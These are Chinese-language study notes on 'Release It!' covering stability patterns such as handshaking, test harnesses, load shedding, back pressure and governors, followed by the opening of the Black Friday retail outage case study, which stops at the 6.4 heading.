> ⚠️ **握手在低层通信协议里无处不在，但在应用层几乎不存在。**

> [!warning] HTTP 不擅长握手
> - 基于 HTTP 的协议（如 **XML-RPC 或 WS-I Basic**）几乎没有握手选择。**HTTP 提供了 “503 Service Unavailable” 表示临时状况 —— 但大多数客户端根本不区分不同的响应码。** 只要不是 “200 OK”、“403 Authentication Required” 或 “302 Found (redirect)”，客户端大概就把响应当成致命错误。**许多客户端甚至把其他 200 系列状态码也当成错误！**
> - **同样地，每种 RPC 技术底下的协议（CORBA、DCOM、Java RMI 等）在「示意自己准备好做生意」这件事上 equally bad。**

> [!note] 握手的本质
> **握手是为了让服务器通过「节流自己的工作量」来保护自己 —— 与其成为任何需求的受害者，服务器应当有办法拒绝进来的工作。**

> [!tip] 作者在 HTTP 世界里能做到的最佳近似
> **让负载均衡器与 Web/应用服务器建立伙伴关系**：
> 1. 负载均衡器周期性 ping Web 服务器上的一个 **“health check” 页面**；
> 2. Web 服务器**通过返回错误页面（HTTP 503 就行）或带错误消息的 HTML 页面**来告诉 LB“我很忙”；
> 3. **LB 随即知道不要再给这台 Web 服务器派任何额外工作。**
>
> ⚠️ **这当然只对 Web 服务有帮助，而且当所有 Web 服务器都忙到连一个页面都出不来时还是会崩掉。**
> **推广**：当有多个服务时，**每个服务都可以提供一个 health check 查询供 LB 使用；LB 在把请求导向某个实例之前先检查它的健康状态 —— 这以相对较小的代价提供了不错的握手。**

> [!note] 何时最有用 + 兜底
> - **当失衡容量导致慢响应时，握手最有价值**：服务器若检测到自己无法满足 SLA，就应有某种办法请调用方**退让（back off）**。
> - 服务器在 LB 后面时，它们对停止向 LB 应答只有**二元的开/关控制** —— **这是一种粗糙的机制。**
> - ✅ **最好的办法是在你自己实现的任何定制协议里内建握手。**
> - **断路器是在调用「无法握手的」服务时可用的权宜之计** —— 你不再礼貌地询问服务器能否处理请求，而是**直接发起调用并跟踪它是否成功**。
> - **总的来说，握手是一项被严重低估、在应用层协议里可以大产出地应用的技术。它是阻止裂纹跨层跳跃（级联失效）的有效方式。**

> [!tip] Remember This（三条）
> 1. **Create cooperative demand control.** —— **握手支持把需求节流到可服务水平 —— 但客户端与服务器都必须被构造成能执行握手。多数常见应用层协议做不到握手。**
> 2. **Consider health checks.** —— 在集群化或负载均衡的服务中使用健康检查，作为实例与 LB 握手的方式。
> 3. **Build handshaking into your own low-level protocols.** —— 若你自建基于 socket 的协议，**把握手内建进去**，让两端都能告知对方自己没有准备好接受工作。

---

#### 5.8 Test Harnesses（p113）

> [!abstract] 为什么不能只用集成测试环境
> **集成测试环境本身的五个问题：**
> 1. **该用哪个版本来测？** 为了最大保证，你希望测的是**发布时将是当前的那些版本** —— **我们可以用归纳法证明，这种方法会把整个公司约束成「同一时间只能测一个新软件」**。（证明留作读者练习。）
> 2. 今日系统的相互依赖织成了一张联锁的网，**集成测试环境会真正变成「单一」的（unitary）—— 一个复制了整个企业真实生产系统的全局集成测试**。这样一个单一环境需要的变更控制，**至少要和实际生产环境一样严格 —— 或许更严格。**
> 3. **更抽象的困难**：**集成测试环境只能验证「依赖都正常工作时」系统的行为。** 即便你能逼远端系统返回错误，**它仍然大体运行在规格之内**（例：“本系统应当返回错误码 14916，除非请求包含最后一次电话消毒的日期”）。
> 4. **本书的主旨却是：每个系统最终都会跑到规格之外**；所以**当远端系统「抽风（wonky）」时测试本地系统的行为至关重要。**
> 5. 除非远端系统的设计者内建了能模拟生产中出现的一整套越界失效的模式，否则**总会有一些行为是集成测试验证不到的。**

> [!note] 解法：为每个集成点的另一端建一个测试装置（test harness）
> **硬件与机械工程师用测试装置由来已久。软件工程师也用 —— 但没有用得像应该的那样「恶毒」。**
> > ⭐ **“A good test harness should be devious. It should be as nasty and vicious as real-world systems will be. The test harness should leave scars on the system under test. Its job is to make the system under test cynical.”**
> > （**一个好的测试装置应当是狡诈的。它要像真实世界的系统一样恶毒。它要在被测系统上留下伤疤。它的职责是让被测系统变得「犬儒」。**）
>
> 好处：**保留甚至增强隔离性**、避免版本锁定问题、**允许在多个地点测试**（而不是那个单一的企业级集成测试环境）。

> [!question] 为什么不用 Mock 对象？（p114 边栏）
> | | Mock 对象 | Test Harness |
> |---|---|---|
> | 位置 | 由单元测试本身控制的一个替代实现；**常用于层与层的边界** | **作为一个独立服务器运行** |
> | 能力 | **只能被训练成产生符合既定接口的行为**；可被设置抛异常，能模拟部分（映射到异常的）失效 | **不受任何接口约束**：可以制造**网络错误、协议错误、应用层错误** |
> | 为什么还需要 harness | — | **如果所有底层错误都保证会被识别、捕获并以正确类型的异常抛出，我们就不需要测试装置了。** |

> [!note] Test harness 应当能模拟的完整失效清单（13 条，可直接抄起来做 checklist）
> 1. 连接被**拒绝**；
> 2. 连接**停在 listen queue 里**直到调用方超时；
> 3. 远端**回 SYN/ACK 然后永不再发任何数据**；
> 4. 远端**只发 RESET 包**；
> 5. 远端**报告一个满的接收窗口并且永不排空数据**；
> 6. 连接已建立，但远端**一个字节都不发**；
> 7. 连接已建立，但**丢包导致重传延迟**；
> 8. 连接已建立，但**远端从不确认收到任何包，导致无休止重传**；
> 9. 服务**接受了请求、发出响应头（假设 HTTP），但永不再发响应体**；
> 10. 服务**每三十秒发一个字节的响应**；
> 11. 服务返回的**是 HTML 而不是期望的 XML**；
> 12. 服务在期望 KB 级时**返回 MB 级**（megabytes when kilobytes are expected）；
> 13. 服务**拒绝所有认证凭据**。
>
> 分类：**网络传输问题 / 网络协议问题 / 应用协议问题 / 应用逻辑问题**。
> > **“With a little mental exercise, you can find failure modes in every layer of the seven-layer OSI model.”**
> > ⚠️ **给应用本身加开关和标志位来模拟这些失效是昂贵且荒谬的 —— 有谁敢在系统被推进生产环境的情况下冒险打开一个 “simulated failure”？集成测试环境只擅长检查第七层（应用层）的失效，而且还不是全部。**

> [!tip] 实现技巧：用端口号区分“恶行”
> **测试装置清楚自己是为测试而生的，没有别的角色。** 虽然真实应用不会直接调用底层网络 API，**测试装置却可以** —— 因此它能**发字节太快或太慢**、能**设置极深的 listen queue**、能**绑定一个 socket 然后永不服务任何连接尝试**。
> **作者的独门技巧 —— 用不同端口表示不同的恶意行为：**
> | 端口 | 行为 |
> |---|---|
> | **10200** | 接受连接但**永不回复** |
> | **10201** | 接受连接并回复，但**回复内容复制自 `/dev/random`** |
> | **10202** | 打开连接**然后立即丢弃** |
> | …… | （以此类推） |
>
> 好处：**不需要在测试装置上切换模式；一个测试装置能同时“搞坏”很多应用。** 它甚至能在开发环境里助力功能测试 —— 让多个开发者从各自工作站打同一个 harness。（当然，让开发者各自跑自己的 killer harness 实例也很有价值。）
> ⚠️ **记住你的测试装置可能真的非常擅长搞坏、甚至杀死应用。让它把请求记录下来并非坏主意 —— 以防你的应用连声呻吟都没留下就死了。**

> [!note] 进阶与终点
> - **注入故障的测试装置能挖出大量隐藏依赖；注入延迟能挖出更多；重排 TCP 包还能再挖出更多。唯一的限制是你的想象力。**
> - 测试装置可以像应用服务器那样设计：**一整套框架 + 可插拔行为**，可被子类化去实现**任何应用层协议，或该协议的任何扭曲版本**。
> - **从广义上说，测试装置通向「**混沌工程** chaos engineering」（Ch17, p325）。**

> [!tip] Remember This（四条）
> 1. **Emulate out-of-spec failures.** —— 调用真实应用只能让你测到**真实应用能故意产生的那些错误**；好的测试装置让你模拟各种混乱的真实世界失效模式。
> 2. **Stress the caller.** —— 测试装置可以产生**慢响应、无响应或垃圾响应**，然后你就能观察应用如何反应。
> 3. **Leverage shared harnesses for common failures.** —— 不必为每个集成点单建一个装置：**一台 “killer” 服务器可以监听多个端口，按你连的端口产生不同失效模式。**
> 4. **Supplement, don’t replace, other testing methods.** —— 它**补充而不是替代**单元测试、验收测试、渗透测试等：**那些验证功能行为；测试装置在保持与远端系统隔离的前提下验证「非功能」行为。**

---

#### 5.9 Decoupling Middleware（p117）

> [!abstract] 一句话
> “Middleware” 是一个不优雅的名字，指代栖身在一个极其混乱空间的那些工具 —— **把从未打算一起工作的系统集成起来**。改名叫 EAI 之后在 2000 年代初火了一阵，然后又退回它那幽暗、吃力不讨好的领域。**它是连接不同自动化孤岛之间的结缔组织。**
> **做得好时，中间件同时完成「集成」和「解耦」：**
> - **集成**：在系统之间搬运数据与事件；
> - **解耦**：让参与方**移除对其他系统的具体了解和直接调用**。
> **既然集成点是稳定性的头号杀手，这看起来是件好事。**

> [!warning] 同步 vs 异步（本节核心）
> **任何同步的「调用并等待响应 / request/reply」形式，都会强制调用系统停下来等待。在此模型中调用系统与接收系统必须同时在活动 —— 它们在时间上同步 —— 尽管可以身处异地。**
> 这一类别涵盖：**RPC、HTTP、XML-RPC、RMI、CORBA、DCOM**，以及任何其他「本地方法调用」的模拟。
> > ⭐ **“Tightly coupled middleware amplifies shocks to the system. Synchronous calls are particularly vicious amplifiers that facilitate cascading failures. Yes, this includes JSON over HTTP, too.”**
> > （**紧耦合中间件会放大对系统的冲击。同步调用是特别恶毒的放大器，会促成级联失效。是的，这「也包括 JSON over HTTP」。**）

> [!info] 建议复习原书图表：第 118 页 - 图 5-4 中间件耦合度谱系
> 一句话概括：从左下到右上依次是 **In-Process Method Calls（共享内存 / 管道 / 信号量 / Windows Events / C 函数 / Java 调用 / 动态库）→ Interprocess Communication → Remote Procedure Calls（DCE RPC / DCOM / RMI / XML-RPC / HTTP：同一时间、不同主机、不同进程）→ Message-Oriented Middleware（MQ / Pub-Sub / SMTP / SMS：不同时间）→ Tuple Spaces（JavaSpaces / GigaSpaces / PySpaces）**。
> **核心结论：消息导向中间件在「空间」和「时间」两个维度上都解耦了端点 —— 因为请求方不会干等着回复，这种中间件不可能产生级联失效。**

> [!note] 具体选项与吐槽
> - 较松耦合的形式：**IBM MQseries** 及任何**基于队列或发布/订阅**的消息系统；也包括**通过 SMTP 或 SMS 的系统间消息** ——
> > （作者吐槽：后两种协议 “**frequently have message brokers implemented with carbon, hydrogen, oxygen, and nitrogen rather than silicon**（它们的消息代理常常是用碳氢氧氮实现的，而不是硅）。**延迟也往往很高。**”）
> - **消息导向中间件用来曾经是你买过的最贵的基础设施之一。如今我们也有非常扎实的开源工具。**

> [!warning] 同步中间件为什么仍然流行 —— 以及它的真实代价
> **同步（紧耦合）中间件的主要优势在于逻辑简单。**
> 例子：客户的信用卡购买需要授权。
> - 用 **RPC 或 XML-RPC** 实现 → 应用可以**清楚地**决定是继续结算流程的下一步，还是把用户送回支付方式页面。
> - 若改成**只发一条请求授权的消息而不等回复** → **系统必须想办法处理「授权请求最终失败」甚至「石沉大海」的情形。**
>
> > **“Designing asynchronous processes is inherently harder.”**
> > 流程必须处理**异常队列、迟到响应、回调（计算机到计算机以及人到人）与各种假设**。**这些决策甚至会牵扯到调用系统的业务赞助方 —— 他们偶尔必须决定可接受的财务风险水平。**

> [!note] 成本结论（本章唯一一个“架构级不可逆决策”）
> **本章大多数模式都可以在不大幅改动系统实现成本的前提下应用 —— 中间件的决策则不同。**
> **从同步 request/reply 转向异步通信必然需要非常不同的设计。这使得切换成本成为必须考虑的因素。**

> [!tip] Remember This（三条）
> 1. **Decide at the last responsible moment.** —— **其他稳定性模式不需要对设计或架构做大规模改动就能实施；而解耦中间件是一个架构决策，它会波及系统的每个部分。这是那些「应尽早而非尽晚」做出的、近乎不可逆的决策之一。**
> 2. **Avoid many failure modes through total decoupling.** —— **你越彻底地解耦各个服务器、各层、各应用，你在集成点、级联失效、慢响应、阻塞线程方面遇到的问题就越少。** 而且解耦的应用**更易适应变化** —— 因为你可以独立于其他参与者去改动任何一个。
> 3. **Learn many architectures, and choose among them.** —— **不是每个系统都需要长成一个「带关系库的三层应用」。学习多种架构风格，为手头问题选择最好的那个。**

---

#### 5.10 Shed Load（p119）

> [!abstract] 一句话
> **服务、微服务、网站与开放 API 都有一个共同点：它们对自己的需求毫无控制（zero control over their demand）。**
> **任何时刻都可能有超过十亿台设备发出请求。无论你的负载均衡器多强、无论如何快速扩容，世界总能造出比你处理得过来的更多的负载。**

> [!note] TCP 的做法（先例）
> **在网络层，TCP 通过 listen queue 来应对连接尝试的洪流。每个未完成连接进入每端口的一个队列；由应用去 accept。当队列满时，新的连接尝试会被 ICMP RST（reset）包拒绝。**
>
> ⚠️ **但 TCP 无法完全救我们：服务往往在连接队列填满之前就倒下了。**
> **糟糕的链式反应：** 几乎总是因为**对某个池化资源的争用** —— 线程开始为等资源而变慢；拿到资源后又因为**过多线程占用了太多 RAM 和 CPU** 而跑得更慢；有时还会被**其他同样耗尽的资源池**加剧。
> **净结果：响应时间不断拉长，直到调用方开始超时。对外部观察者来说，「非常非常慢」和「挂了」没有区别。**

> [!tip] 正确做法
> **服务应当模仿 TCP 的做法：负载过高时，开始拒绝新的工作请求。这与 Fail Fast 相关。**
> - **理想定义：“load is too high” = 服务监控自身相对于 SLA 的性能。当请求耗时超过 SLA，就该 shed load。**
> - 做不到的话：**在应用里保留一个信号量（semaphore），只允许一定数量的并发请求进入系统。**
> - 在“接受连接”与“处理请求”之间加一个队列效果类似，**但代价是复杂性和延迟两方面。**
> - **当有负载均衡器时，单个实例可以在其健康检查页面上返回 503，告诉 LB 先退避一会儿。**
> - ★ **在系统或企业的边界内部，用**背压**（Create Back Pressure, p120）在同步耦合的服务间创造均衡吞吐更高效。在这些场景下，把 Shed Load 作为次要措施。**

> [!note] Remember This（三条）
> 1. **You can’t out-scale the world.** —— **无论基础设施多大、扩展多快，世界拥有的人和设备都超出你能支撑的量。如果你的服务暴露在无控需求之下，你就必须能在世界对你发疯时 shed load。**
> 2. **Avoid slow responses using Shed Load.** —— **制造慢响应是在当 bad citizen。控制住响应时间，而不是慢到调用方超时。**
> 3. **Use load balancers as shock absorbers.** —— **单个实例可以上报 HTTP 503 来换取喘息空间；负载均衡器非常擅长快速回收连接。**

---

#### 5.11 Create Back Pressure（p120）

> [!abstract] 一句话
> **每一个性能问题都始于某个队列在排队。** 可能是某个 socket 的 listen queue、可能是 OS 的 run queue、可能是数据库的 I/O queue。

> [!note] 队列必须有界 —— **利特尔法则** $L = \lambda W$
> **如果一个队列是无界的，它能吃掉所有可用内存。随着队列变长，一件工作走完整个队列所需的时间也会变长。**
> 由 **Little’s Law**：
> $$L = \lambda W \quad \Longleftrightarrow \quad W = \frac{L}{\lambda}$$
> 其中 $L$ = 系统中顾客（待处理项）的长期平均数；$\lambda$ = 有效到达速率；$W$ = 一项工作在系统中的平均驻留时间。
> **因此当队列长度趋于无穷时，响应时间也趋于无穷：**
> $$\lim_{L \to \infty} W = \lim_{L \to \infty} \frac{L}{\lambda} = \infty$$
> **我们真的不想在系统里放无界队列。**

> [!question] 队列满了怎么办？（只有四个选项，全都让人不快）
> | 选项 | 说明 |
> |---|---|
> | ① **Pretend to accept but drop it on the floor** | 假装接受新项，实际丢掉 |
> | ② **Accept the new item and drop something else** | 接受新项、把队列里另一样丢掉 —— **对「价值随时间迅速衰减」的数据（如行情、监控采样），丢最旧的往往最好** |
> | ③ **Refuse the item** | 拒绝该项（→ Shed Load） |
> | ④ **Block the producer until there is room** | **阻塞生产者 —— 这是一种流量控制，让队列向上游施加背压** |

> [!note] TCP 的背压实现
> **TCP 用每个包里的额外字段创造背压：一旦窗口满了，发送方在未被释放前不允许再发。TCP 窗口的背压会让发送方的发送缓冲区填满 —— 此时后续对该 socket 的 write 调用会阻塞。**
> **机制会变，但思路始终是：降低生产者的速度，直到消费者追上来。**

> [!warning] 两条重要限制
> 1. **背压显然会导致阻塞线程。** ★ **必须区分「因临时状况产生的背压」与「因为某个消费者彻底坏了而产生的背压」。**
>    **背压模式最好与异步调用/异步编程配合使用 —— 任何一种 Rx 框架都能帮上忙，actor 或 channel（若语言支持）也可以。**
> 2. **背压只有在「消费者池是有限的」时才有助于管理负载** —— 因为当上游极其多样时，对他们没有系统性的影响。

> [!tip] 完整案例：create tag API（p121）
> 场景：系统给用户提供「在特定位置创建用户自定义 tag」的 API，被原生 App 与 Web App 使用。
> - 内部存在某个**可以创建与新索引 tag 的速率上限**，受存储与索引技术限制。
> - **当 “create tag” 调用速率超过存储引擎上限时会怎样？调用越来越慢。没有背压的话，这会导致渐进式减速，直到 API 看起来离线。**
>
> **方案 A（粗粒度）**：用一个**阻塞队列**做 “create tag” 调用 —— **每台 API 服务器允许 100 个并发存储引擎调用；第 101 个调用到达时，调用线程阻塞，直到队列里空出一个槽位。那次阻塞就是背压。API 服务器无法比被允许的速度更快地发起调用。**
> - ⚠️ **缺陷：每台服务器 100 的固定上限非常粗糙 —— 可能出现一台 API 服务器有阻塞线程、另一台却还有空闲槽位。**
>
> **方案 B（更好）**：**把阻塞放在接收端** —— 让 API 服务器想发多少就发多少，但给现成的存储引擎**包一层服务**：由它接收调用、**测量响应时间**、**动态调整内部队列大小**以最大化吞吐并保护引擎。
>
> ⚠️ **但无论如何，API 服务器终究还是有一个线程在等一次调用。如 Blocked Threads（p62）所见，阻塞线程是通往宕机的快车道。**
> > ★ **“At the edge of your system boundary, blocked threads will frustrate a user or provoke a retry loop. As such, back pressure works best **within a system boundary**. At the edges, you also need load shedding and asynchronous calls.”**
>
> **正确用法**：**API 服务器应当用一个线程池接收调用，用另一组线程发起对存储的出站调用。这样当出站调用阻塞时，请求处理线程可以超时、解除阻塞并返回 HTTP 503。** 或者，**把 "create tag" 命令丢进队列稍后做索引 —— 那么返回 HTTP 202 更合适。**

> [!note] 语义提醒
> **你系统边界内的消费者会把背压体验为一个性能问题或超时。事实上它确实指示了一个真实的性能问题 —— 消费者们共同产生了超过提供方处理能力的负载！**
> **但这并不总意味着该怪提供方** —— 它可能应付“正常”流量绰绰有余，**只是某一个消费者发疯了、开始吞吃 Cincinnati。** 这可能是自我拒绝攻击，也可能只是流量的有机变化。
> **当背压生效时，监控需要知道这件事 —— 这样你就能分辨这是一次随机波动还是一个趋势。**

> [!tip] Remember This（三条）
> 1. **Back Pressure creates safety by slowing down consumers.** —— **消费者会体验到减速。唯一的替代方案是让他们把提供方压崩。**
> 2. **Apply Back Pressure within a system boundary.** —— **跨边界时改用 Shed Load** —— **尤其当「整个互联网」是你的用户群时。**
> 3. **Queues must be finite for response times to be finite.** —— 队列满时你只有几个选项，全都令人不快：丢数据、拒绝工作、或阻塞。**消费者必须小心不要永久阻塞。**

---

#### 5.12 Governor（p123）

> [!abstract] 一句话
> **Reddit 事故（Force Multiplier, p80）的硬币另一面**：一个**作业调度器**为了在截止期限前处理完队列，**拉起了过多的计算实例** —— 工作还是做不完，**而且更伤人的是，那个月云厂商的发票是用科学记数法写的。**
>
> **自动化没有判断力。它出错时，往往错得非常快。等人类感知到问题时，已经是一个「如何恢复」而不是「如何干预」的问题了。**

> [!note] 关键方法论（必背）
> **我们如何在不为每件事都把人放进回路的前提下，允许人工干预？**
> | 交给 | 因为 |
> |---|---|
> | **自动化** | 它擅长人类不擅长的事：**重复性任务**与**快速响应** |
> | **人** | 人擅长自动化不擅长的事：**在更高层次上感知整体状况（perceiving the whole situation at a higher level）** |

> [!note] 灵感来源：**18 世纪的技术**
> 蒸汽机时代之前，动力来自肌肉（人或动物）。**蒸汽工程师很快发现，机器有可能跑得太快以至于金属断裂 —— 零件在张力下飞散、或在压力下咬死。机器和附近的人都会遭殃。**
> **解法就是 governor（调速器）：它限制引擎的速度。即便动力源可以驱动得更快，调速器也会阻止它以不安全的 RPM 运行。**
> **我们可以在软件里创造 governor 来降低动作发生的速率 —— Reddit 的做法是给 autoscaler 加逻辑，规定它一次只能关闭某个百分比的实例。**

> [!warning] Governor 的三个设计属性
> 1. **有状态且感知时间（stateful and time-aware）** —— 它知道在一段时间内已经采取了哪些动作。
> 2. **必须是非对称的（asymmetric）** —— **大多数动作都有一个「安全」方向和一个「不安全」方向。**
> > **关停实例是不安全的。删除数据是不安全的。屏蔽客户端 IP 地址是不安全的。**
> 3. **存在张力 → U 形响应曲线**：**“安全”的定义之间经常有张力 —— 关停实例对可用性不安全，而拉起实例对成本不安全。这两股力并不会彼此抵消，而是定义了一条 U 形曲线：任何一个方向走得太远都是坏的。**
> > 这意味着动作在**某个范围内是安全的、超出范围就不安全** —— **你的 AWS 预算也许允许一千台 EC2 实例，但如果 autoscaler 开始朝两千台去了，它就需要慢下来。**
> > **你可以把这条 U 形曲线理解为 governor 的响应曲线：在安全区内动作很快；超出范围后，governor 施加越来越大的阻力。**

> [!note] 目的
> **governor 的全部意义就是把事情慢下来到足以让人参与进来的程度。** 自然这也就意味着要连到监控上：既**告警人类出现了情况**，又**给他们足够的可见性去理解正在发生的事**。

> [!tip] Remember This（三条）
> 1. **Slow things down to allow intervention.** —— **当事情即将脱轨时，我们常常发现自动化工具正把油门推到底。人类更擅长态势思考（situational thinking），所以我们需要为自己创造干预的机会。**
> 2. **Apply resistance in the unsafe direction.** —— **关停、删除、屏蔽这些事都极可能中断服务。自动化会让它们跑得飞快，所以你应该加一个 Governor，为人类争取干预时间。**
> 3. **Consider a response curve.** —— 动作在一个定义好的范围内可能是安全的；**超出范围后它们应当遇到递增的「阻力」—— 通过降低其发生速率来实现。**

---

#### 5.13 Wrapping Up（p125）

> [!abstract] 概率论的最后一课（说服力极强，值得背诵）
> **随着时间推移，即使是令人震惊地不可能的条件组合也终将发生。**
> 当你发现自己说 “**这件事发生的概率是天文数字级的（astronomical）**” 时，想想这个：
> - **一个小型服务可能每天处理一千万次请求，三年下来就是 $10^7 \times 365 \times 3 = 10{,}950{,}000{,}000$ 次出错机会 —— 超过一百亿次。**
> - **天文观测表明，银河系中有四千亿颗恒星（$4\times10^{11}$）。天文学家认为一个数字「足够接近」的标准是在 10 倍因子之内。**
> > **“Astronomically unlikely coincidences happen all the time.”（天文级不可能的巧合一直在发生。）**

> [!note] 全书 Part I 的收尾结论
> - **失效不可避免。我们的系统、以及我们依赖的系统，都会以大大小小的方式失效。**
> - **稳定性反模式会放大瞬时事件、加速裂纹。避开反模式不能阻止坏事发生，但能在坏事发生时把损害降到最低。**
> - > **“Judiciously applying these stability patterns results in software that stays up, come hell or high water. The key to applying these patterns successfully is **judgment**. Examine the software’s requirements cynically. View other enterprise systems with suspicion and distrust — any of them can stab you in the back. Identify the threats, and apply stability patterns appropriate to each threat. **Paranoia is good engineering.**”**
> > （**审慎地应用这些稳定性模式，会让软件即使天塌地陷也能站着。成功应用的关键在于「判断力」。犬儒地审视软件的需求；带着怀疑与不信任看待其他企业系统 —— 任何一个都可能背后捅刀。识别威胁，并针对每个威胁应用合适的稳定性模式。偏执是好的工程。**）
> - 转折：**我们的生产环境已经不太像一台台式机或笔记本了** —— 从网络配置与性能，到安全限制与运行时限制，一切都不同了。**下一部分，我们要看「为生产运维而设计」。**

---

## Part II — Design for Production（p128）

> [!abstract] Part II 主线
> 上一部分解决「活下来」，本部分解决「长期活在生产里」。Ch7 给出分层框架（Foundation → Instances → Interconnect → Control Plane → Operations），后续章节逐层向外：Ch8 单个实例（代码 / 配置 / 透明性）、Ch9 互联（DNS / 负载均衡 / 服务发现）、Ch10 控制平面、Ch11 安全。

---

### 第 6 章 Case Study: Phenomenal Cosmic Powers, Itty-Bitty Living Space（p129）

> [!abstract] 案例摘要（必背）
> **黑色星期五，一家上线才一个夏天的在线商城全线崩溃。**
> 事故链条：**营销在周五报纸夹页里投放「周一前下单免费送货上门」→ 需要调用排班系统的请求暴涨 → 排班系统 4 台服务器里 2 台因假日周末停机维护、1 台莫名故障，只剩 1 台（并发 25）面对订单管理系统的 90 并发 → 排班系统 CPU 100% → 订单管理系统 450 线程全阻塞在外部集成点 → 前端 100 台 DRP、3,000 线程全阻塞在「没有超时的资源池」上 → 整站下线，损失约 $1,000,000/小时。**
> **救火手段：把「排班请求专用连接池」的 max 设为 0（等于禁用这座不可用的外部集成），走不正确但可控的降级 —— 5 分钟恢复服务（如果重启所有服务器要 6 小时以上）。**

#### 6.0 引子：零售业自己的历法（p129）

> [!info] 背景知识（理解为什么 holiday season 无法用「通用日历」来规划容量）
> - 1550 年代中期，卡拉布里亚的一位医生 **Aloysius Lilius** 发明新历法以修复儒略历的 bug。儒略历存在**累积漂移**：几百年后，官方的至日日期会比实际天象早好几周。
> - **Lilius 的历法用了复杂的修正与反向修正。在一个 400 年周期里，日历日期最多偏差 2.25 天，但它们是「可预测地、周期性地」变化 —— 总误差是循环的，而不是累积的。**
> - 由教皇格列高利十三世颁行 → 于是叫**格列高利历**而不是 Lilian 历。（作者吐槽：“他们只用你的脑子，从不给你署名。”）
> - ⭐ **但世界上没有任何生意真的活在格列高利历里。每个行业都有自己的内部年历（internal almanac）：**
> | 行业 | 年历锚点 |
> |---|---|
> | 健康保险公司 | **open enrollment（开放参保期）**，所有计划都以它为基准 |
> | 花店 | **情人节与母亲节**；上游**哥伦比亚的花农**把农业年度调整到能产出那些花 |
> | **零售商** | **所谓的「假日季（holiday season）」** |

> [!note] 零售商年历的三组硬数字
> - **圣诞节、光明节、宽扎节都挤得很近**；因为 “Christmahannukwanzaakah” 在会上没法板着脸念出来，所以他们改叫「假日季」。
> - **不要被误导 —— 零售商对假日季的兴趣是纯功利主义的（ecumenical），有人甚至会说是犬儒的。**
> - ⭐ **一家零售商全年营收的「高达 50%」发生在 11 月 1 日至 12 月 31 日之间。**
> - **感恩节（11 月第 4 个星期四）是零售假日季的实质性起点** —— 此时距离季末通常**不到 30 天**。**截止期限带来的动力跨越了宗教边界。购物者恐慌涌现，形成一种集体现象，叫黑色星期五。**
> - **实体店的客流可以一夜之间翻四倍。在线商店的流量可以增加 1,000%。**
> > **“This is the real load test, the only one that matters.”（这才是真正的负载测试，唯一重要的那一个。）**

#### 6.1 Baby’s First Christmas（p130）

> [!note] “上线新网站就像养新生儿”
> 客户的在线商城是**夏天上线的**。上线后的几周几月一次次证明这一点：**半夜被叫醒、不断发现惊悚的秘密**（例如：“天呐！你们都给这孩子喂了……橙色橡皮泥？” 或 “什么？他们为什么在渲染页面时解析内容？”）

> [!note] 谨慎乐观的三个根据
> | 依据 | 细节 |
> |---|---|
> | ① 容量翻倍 | **生产服务器数量几乎翻了一倍** |
> | ② 硬数据 | **站点在当前负载下稳定** 是有硬数据支撑的：几次突发（主要是**标价错误的商品**）给了可测量的流量尖峰，尖峰大到能看出**页面延迟从哪里开始爬升** → 对「什么量级会把站点拖垮」有良好体感 |
> | ③ **可见性与控制力**（最关键） | 凭借应用服务器自身能力 + 团队围绕它构建的工具，**我们对这家在线商城内部的可视性与控制力，超过我做过的任何其他系统。这最终成为「一个艰难但成功的感恩节周末」与「一场彻底灾难」之间的差别。** |

> [!note] 值守安排（真实运维组织形态）
> - 几个从劳动节起周末值班的人拿到了休假通行证；作者获得**四天探亲假**，带家人去三个州外的父母家过感恩节。同时安排了**周末 24 小时现场值守**。
> - **本地工程团队** vs **主站点运维中心（SOC）** —— SOC 在另一座城市，**一天 24 小时由高技能工程师值守**。通常夜班和周末是 SOC 在监控管理；**本地工程团队是 SOC 的后备，是他们遇到无已知解法问题时的升级路径。**
> - 本地团队规模远不足以常年 24/7 驻场，但为感恩节周末这个有限区间想出了办法。作者（前童子军，“Be prepared”）还是把笔记本塞进了塞满行李的家用面包车。

#### 6.2 Taking the Pulse（p131）

> [!note] 作者的秘密武器：自制采样脚本
> - 周三晚上到父母家立刻架起笔记本。**“只要给我宽带和一部手机，我就能在任何地方工作。”** 用父母的 **3 MB cable broadband** + **PuTTY** 登录 **jumphost**，启动采样脚本。
> - **大多数负载测试是在测试跑完之后才给结果。因为数据来自负载发生器而不是被测系统内部，所以它是一种 “black-box” 测试。**
> - 为了从负载测试里挖到更多信息，作者一开始用**应用服务器的 HTML 管理 GUI** 查看生命体征：**延迟（latency）、可用堆内存（free heap memory）、活动请求处理线程、活动会话数**。
> > ⭐ **“如果你事先不知道自己在找什么，GUI 是探索系统的好办法。如果你确切知道想要什么，GUI 就变得乏味。而如果你需要一次看三四十台服务器，GUI 会变得完全不切实际。”**
> - 于是他写了一批 **Perl 模块去「屏幕抓取（screen-scrape）」管理 GUI**，解析 HTML 取值。这些模块还能**获取/设置属性值、调用组件上的方法**（内置的和自定义的都行）—— **因为整个管理 GUI 都是基于 HTML 的，应用服务器根本分不清对面是 Perl 模块还是浏览器。**
> - 于是有了这样一组脚本：**采样所有应用服务器的生命体征 → 打印明细与汇总结果 → sleep 一会儿 → 循环。**

> [!tip] 全书关于监控最有味道的一段
> **“它们是很简单的指标，但在站点上线以来的时间里，我们所有的人都通过盯这些数字学会了这座站点的正常节律与脉搏。只要瞄一眼，我们就知道七月某个星期二中午什么是正常的。如果会话数偏离了惯常包络，如果下单数看起来就是不对劲，我们会知道。”**
> > **“It’s really surprising how quickly you can learn to smell problems. Monitoring technology provides a great safety net, pinpointing problems when they occur, but nothing beats the pattern-matching power of the human brain.”**
> > （你学会「闻出」问题的速度之快令人惊讶。监控技术提供了出色的安全网，能在问题发生时定位它们；**但没有什么比得上人脑的模式匹配能力。**）

#### 6.3 Thanksgiving Day（p132）

> [!note] 感恩节当天的数据（逐步站荷上升）
> | 时点 | 数据 |
> |---|---|
> | 清晨（作者还没喝上咖啡） | **清晨的会话数已经抵得上正常一周里最忙那天的峰值时段** |
> | 同上 | **订单数量高到作者打电话给自家 DBA 确认订单没有被重复提交**（确认没有） |
> | **中午** | **客户下单量已等于典型一周的总量** |
> | 中午 | **页面延迟（page latency）** —— 我们对响应时间和站点整体表现的汇总指标 —— **明显承压但仍属正常（nominal）。更好的是：即使会话数和订单数不断攀升，它随时间保持稳定。** |
> | **傍晚** | **一天的订单量等于当月到那时的全部订单量** |
> | **午夜** | **一天的订单量等于整个十月的总量 —— 而且站点撑住了。它通过了第一次杀手级负载测试。** |

#### 6.4 Black Friday（p132）

> [!note] 崩溃时刻：在城另一头接到的电话
